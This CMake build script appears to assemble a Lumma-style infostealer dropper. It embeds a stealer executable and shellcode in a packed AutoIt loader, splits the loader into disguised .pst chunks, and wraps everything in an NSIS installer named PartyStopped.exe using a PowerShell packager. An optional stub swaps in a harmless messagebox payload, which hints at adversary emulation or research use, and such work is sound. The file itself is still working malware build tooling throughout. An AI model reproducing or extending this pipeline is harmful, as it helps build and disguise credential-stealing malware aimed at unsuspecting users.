set(AUTOIT_SOURCE_DIR "${CMAKE_CURRENT_SOURCE_DIR}/autoit")
set(NSIS_SOURCE_DIR   "${CMAKE_CURRENT_SOURCE_DIR}/nsis")

set(LOADER_AU3_PATH "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>/loader.au3")
set(LOADER_A3X_PATH "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>/L.a3x")

if(LIMU_BUILD_INSTALLER_STUB)
    message(STATUS "Lumma: Using the 32 bit messagebox payload in place of stealer")
    set(STEALER "${CMAKE_CURRENT_SOURCE_DIR}/messagebox32.exe")
endif()

# Generate the compiled AutoIt script which contains the embedded payload and loader
add_custom_command(
    OUTPUT
        "${LOADER_A3X_PATH}"
    DEPENDS
        shellcode
        stealer
    WORKING_DIRECTORY 
        "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>"
    COMMAND
        "${LOADER_PACKAGER}" "${LOADER_AU3_PATH}" "${AUTOIT_SOURCE_DIR}/loader.au3.in" "${STEALER}" "${LOADER_SHELLCODE}" 
    COMMAND
        tools::aut2exe /in loader.au3 /out L.a3x /console /comp 2 /pack
    COMMAND
        "${CMAKE_COMMAND}" -E copy_if_different "$<TARGET_FILE:tools::autoit3>" "${CMAKE_CURRENT_BINARY_DIR}"
    COMMENT
        "Compiling AutoIt script ${LOADER_AU3_PATH} -> ${LOADER_A3X_PATH}"
)

# Prepare AutoIT script and related files for installer
add_custom_command(
    OUTPUT
        "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>/PartyStopped.exe"
    DEPENDS
        "${LOADER_A3X_PATH}"
    COMMAND
        powershell.exe -File "${NSIS_SOURCE_DIR}/packager.ps1" -AutoItScript "${LOADER_A3X_PATH}" -AutoItExec "$<TARGET_FILE:tools::autoit3>" -BatchScript "${NSIS_SOURCE_DIR}/loader.bat.in" -OutputDir "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>"
    COMMAND 
        tools::makensis /NOCD "${NSIS_SOURCE_DIR}/installer.nsi"
    COMMENT
        "Prepare AutoIT script and related files for installer, build installer"
    WORKING_DIRECTORY 
        "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>"
)

# Build NSIS Installer
add_custom_target(
    installer
    DEPENDS
        "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>/PartyStopped.exe"
)

install(
    FILES
        "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>/plane.pst"
        "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>/truck.pst"
        "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>/PartyStopped.exe"
    DESTINATION
        "$<CONFIG>"
)

# .pst files that represent chunks of the AutoIT loader script
install(
    DIRECTORY
        "${CMAKE_CURRENT_BINARY_DIR}/$<CONFIG>/autoitscriptchunks"
    DESTINATION
        "$<CONFIG>"
)

install(
    FILES
		"${LOADER_AU3_PATH}"
		"${LOADER_A3X_PATH}"
    DESTINATION
        "$<CONFIG>"
)
